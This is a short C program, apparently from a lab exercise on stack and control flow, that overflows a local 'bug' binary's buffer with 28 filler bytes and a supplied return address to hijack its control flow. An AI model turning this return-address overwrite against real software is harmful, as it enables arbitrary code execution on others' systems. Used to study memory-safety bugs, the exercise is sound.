#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

int main(int argc, char **argv)
{
    if (argc != 2) {
        fprintf(stderr, "usage: %s <hacker-address>\n", argv[0]);
        return 2;
    }

    if (sizeof(uintptr_t) != 4) {
        fprintf(stderr, "hack requires a 32-bit build\n");
        return 2;
    }

    const uintptr_t hacker_address = (uintptr_t)strtoull(argv[1], NULL, 0);
    enum { return_offset = 28 };
    char code[return_offset + sizeof(uintptr_t) + 1];
    memset(code, 'A', return_offset);
    memcpy(code + return_offset, &hacker_address, sizeof(hacker_address));
    code[sizeof(code) - 1] = '\0';
    char *const child_argv[] = {
        "./build/t02-stack-and-control-flow/bug",
        code,
        NULL,
    };
    execv(child_argv[0], child_argv);
    perror("execv");
    return 1;
}
